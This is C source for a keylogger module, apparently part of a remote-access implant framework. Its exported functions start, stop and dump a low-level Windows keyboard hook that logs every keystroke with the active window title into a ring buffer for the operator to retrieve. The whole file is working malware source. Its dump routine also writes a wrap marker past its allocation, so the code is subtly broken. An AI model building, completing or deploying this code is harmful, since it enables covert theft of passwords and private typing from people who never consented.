#include "../module_interface.h"

static MODULE_INFO g_info = {
    .version     = MODULE_VERSION,
    .name        = "keylogger",
    .description = "Low-level keyboard hook keylogger with window title capture"
};

MODULE_API MODULE_INFO* WINAPI PRISM_GETINFO(void) { return &g_info; }
MODULE_API void WINAPI PRISM_CLEANUP(PBYTE output) { if (output) HeapFree(GetProcessHeap(), 0, output); }

#define LOG_SIZE (64 * 1024)

// Ring-buffer log (M8). The old fixed buffer silently dropped every keystroke
// once it hit 64 KB; this overwrites the oldest data and stamps a marker so the
// operator can tell the log wrapped.
static char   g_log[LOG_SIZE];
static DWORD  g_log_pos = 0;
static BOOL   g_log_wrapped = FALSE;
static HHOOK  g_hook = NULL;
static HANDLE g_thread = NULL;
static BOOL   g_running = FALSE;
static char   g_last_window[256] = { 0 };
static HWND   g_last_hwnd = NULL;   // cheap to compare, drives window-title refresh

static void log_append(const char* text) {
    DWORD len = (DWORD)strlen(text);
    // Single-writer access: the LL keyboard hook dispatches on the thread
    // that installed it (g_thread), and the dump path also runs there
    // (PRISM_ENTRY is invoked from the operator's transport callback, which
    // runs on g_thread's message-loop thread for the implant binary, and
    // synchronously on the reflective-loader thread for the DLL case).
    // No cross-thread race on g_log, so no critical section is needed.
    for (DWORD i = 0; i < len; i++) {
        g_log[g_log_pos] = text[i];
        g_log_pos = (g_log_pos + 1) % LOG_SIZE;
        if (g_log_pos == 0) g_log_wrapped = TRUE;
    }
}

static LRESULT CALLBACK keyboard_proc(int nCode, WPARAM wParam, LPARAM lParam) {
    if (nCode >= 0 && wParam == WM_KEYDOWN) {
        KBDLLHOOKSTRUCT* kb = (KBDLLHOOKSTRUCT*)lParam;

        // Refresh window title only when the foreground HWND changes (cheap
        // compare), NOT on every keystroke. GetWindowTextA can block on a hung
        // window and exceed LowLevelHooksTimeout (~300ms) -> OS silently
        // uninstalls the hook. (M9)
        HWND fg = GetForegroundWindow();
        if (fg && fg != g_last_hwnd) {
            g_last_hwnd = fg;
            char title[256] = { 0 };
            GetWindowTextA(fg, title, sizeof(title));
            if (strcmp(title, g_last_window) != 0) {
                strncpy(g_last_window, title, sizeof(g_last_window) - 1);
                g_last_window[sizeof(g_last_window) - 1] = '\0';
                char header[300];
                wsprintfA(header, "\r\n[%s]\r\n", title);
                log_append(header);
            }
        }

        // ToUnicode is fast + non-blocking — safe to keep in the hook.
        BYTE state[256];
        GetKeyboardState(state);
        WCHAR buf[4] = { 0 };
        int result = ToUnicode(kb->vkCode, kb->scanCode, state, buf, 4, 0);

        if (result > 0) {
            char mb[8] = { 0 };
            WideCharToMultiByte(CP_ACP, 0, buf, result, mb, sizeof(mb), NULL, NULL);
            log_append(mb);
        } else {
            const char* special = NULL;
            switch (kb->vkCode) {
                case VK_RETURN:  special = "[ENTER]\r\n"; break;
                case VK_TAB:     special = "[TAB]"; break;
                case VK_BACK:    special = "[BS]"; break;
                case VK_ESCAPE:  special = "[ESC]"; break;
                case VK_SPACE:   special = " "; break;
                case VK_LEFT:    special = "[LEFT]"; break;
                case VK_RIGHT:   special = "[RIGHT]"; break;
                case VK_DELETE:  special = "[DEL]"; break;
            }
            if (special) log_append(special);
        }
    }
    return CallNextHookEx(g_hook, nCode, wParam, lParam);
}

static DWORD WINAPI keylog_thread(LPVOID param) {
    (void)param;
    g_hook = SetWindowsHookExA(WH_KEYBOARD_LL, keyboard_proc, GetModuleHandleA(NULL), 0);
    if (!g_hook) return 1;

    MSG msg;
    while (g_running && GetMessageA(&msg, NULL, 0, 0)) {
        TranslateMessage(&msg);
        DispatchMessageA(&msg);
    }

    UnhookWindowsHookEx(g_hook);
    g_hook = NULL;
    return 0;
}

// Args: "start" | "stop" | "dump"
MODULE_API DWORD WINAPI PRISM_ENTRY(PBYTE args, DWORD args_len, PBYTE* output, DWORD* output_len) {
    if (!args || args_len == 0) {
        const char* err = "usage: <start|stop|dump>";
        *output_len = (DWORD)strlen(err);
        *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
        memcpy(*output, err, *output_len);
        return MOD_ERROR;
    }

    char cmd[32];
    DWORD copy_len = min(args_len, sizeof(cmd) - 1);
    memcpy(cmd, args, copy_len);
    cmd[copy_len] = '\0';

    if (_stricmp(cmd, "start") == 0) {
        if (g_running) {
            const char* msg = "already running";
            *output_len = (DWORD)strlen(msg);
            *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
            memcpy(*output, msg, *output_len);
            return MOD_SUCCESS;
        }
        g_running = TRUE;
        g_log_pos = 0;
        g_log_wrapped = FALSE;
        g_last_hwnd = NULL;
        g_last_window[0] = '\0';
        g_log[0] = '\0';
        g_thread = CreateThread(NULL, 0, keylog_thread, NULL, 0, NULL);
        const char* msg = "keylogger started";
        *output_len = (DWORD)strlen(msg);
        *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
        memcpy(*output, msg, *output_len);
        return MOD_SUCCESS;

    } else if (_stricmp(cmd, "stop") == 0) {
        g_running = FALSE;
        if (g_thread) {
            PostThreadMessageA(GetThreadId(g_thread), WM_QUIT, 0, 0);
            WaitForSingleObject(g_thread, 3000);
            CloseHandle(g_thread);
            g_thread = NULL;
        }
        const char* msg = "keylogger stopped";
        *output_len = (DWORD)strlen(msg);
        *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
        memcpy(*output, msg, *output_len);
        return MOD_SUCCESS;

    } else if (_stricmp(cmd, "dump") == 0) {
        // Walk the ring in chronological order. If wrapped, oldest data starts
        // at g_log_pos; otherwise it's a linear [0, g_log_pos).
        DWORD out_len = g_log_wrapped ? LOG_SIZE : g_log_pos;
        *output = (PBYTE)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, out_len + 16);
        if (!*output) { *output_len = 0; return MOD_ERROR; }
        DWORD pos = 0;
        if (g_log_wrapped) {
            const char* mark = "[...log wrapped — oldest entries lost...]\r\n";
            DWORD mlen = (DWORD)strlen(mark);
            memcpy(*output, mark, mlen); pos = mlen;
            memcpy(*output + pos, g_log + g_log_pos, LOG_SIZE - g_log_pos); pos += LOG_SIZE - g_log_pos;
            memcpy(*output + pos, g_log, g_log_pos); pos += g_log_pos;
        } else {
            memcpy(*output, g_log, g_log_pos); pos = g_log_pos;
        }
        *output_len = pos;
        return MOD_SUCCESS;
    }

    const char* err = "unknown command";
    *output_len = (DWORD)strlen(err);
    *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
    memcpy(*output, err, *output_len);
    return MOD_ERROR;
}
